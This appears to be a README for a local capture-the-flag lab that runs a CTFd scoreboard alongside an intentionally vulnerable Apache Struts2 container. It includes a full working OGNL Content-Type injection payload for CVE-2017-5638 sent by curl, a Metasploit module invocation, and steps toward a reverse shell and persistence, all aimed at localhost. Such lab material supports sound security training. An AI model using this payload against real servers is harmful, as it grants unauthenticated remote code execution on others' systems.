| | |
|---|---|
| **ID** | 5 |
| **CTFd (scoreboard)** | `http://127.0.0.1:8000` |
| **Challenge target** | `http://127.0.0.1:8090` |
| **Vulnerability** | Apache Struts2 CVE-2017-5638 |
| **CVSSv3** | 10.0 Critical |
| **Container names** | `octorig-ctfd`, `octorig-struts2` |

---

## Start / Stop

```bash
./octorig.sh start 5
./octorig.sh stop 5
```

---

## What It Covers

Two containers run together:

- **CTFd** — a full CTF scoreboard. Replicates the HackTheBox / CTFd competition experience. Set up challenges, teams, and flags through the admin UI.
- **Struts2 target** — a vulnerable Apache Struts2 application exploitable via CVE-2017-5638 (unauthenticated RCE through a malformed `Content-Type` header).

---

## CVE-2017-5638 — Apache Struts2

A OGNL expression injection vulnerability in the Jakarta Multipart parser. Sending a crafted `Content-Type` header triggers server-side expression evaluation with no authentication required.

**Affected versions:** Struts 2.3.5 – 2.3.31, 2.5 – 2.5.10

### Manual Exploit

```bash
curl -s http://127.0.0.1:8090/ \
  -H 'Content-Type: %{(#_="multipart/form-data").(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context["com.opensymphony.xwork2.ActionContext.container"]).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd="id").(#iswin=(@java.lang.System@getProperty("os.name").toLowerCase().contains("win"))).(#cmds=(#iswin?{"cmd.exe","/c",#cmd}:{"/bin/bash","-c",#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.commons.io.IOUtils@toString(#process.getInputStream()))).(new com.opensymphony.xwork2.util.logging.commons.CommonsLogger(null).info(#ros))}'
```

Or use Metasploit:

```bash
use exploit/multi/http/struts2_content_type_ognl
set RHOSTS 127.0.0.1
set RPORT 8090
set TARGETURI /
run
```

---

## CTFd Setup (First Run)

1. Open `http://127.0.0.1:8000`
2. Complete the setup wizard (name, admin account)
3. Create a challenge manually:
   - **Name:** Struts2 RCE
   - **Flag:** Create a flag file on the target — `echo "flag{...}" > /root/flag.txt`
   - **Value:** 100 points
4. Read the flag from the target via RCE and submit through CTFd

---

## Suggested Workflow

1. Get RCE on the Struts2 container
2. Escalate to read `/root/flag.txt`
3. Submit the flag through the CTFd scoreboard
4. Try to achieve a reverse shell and maintain access
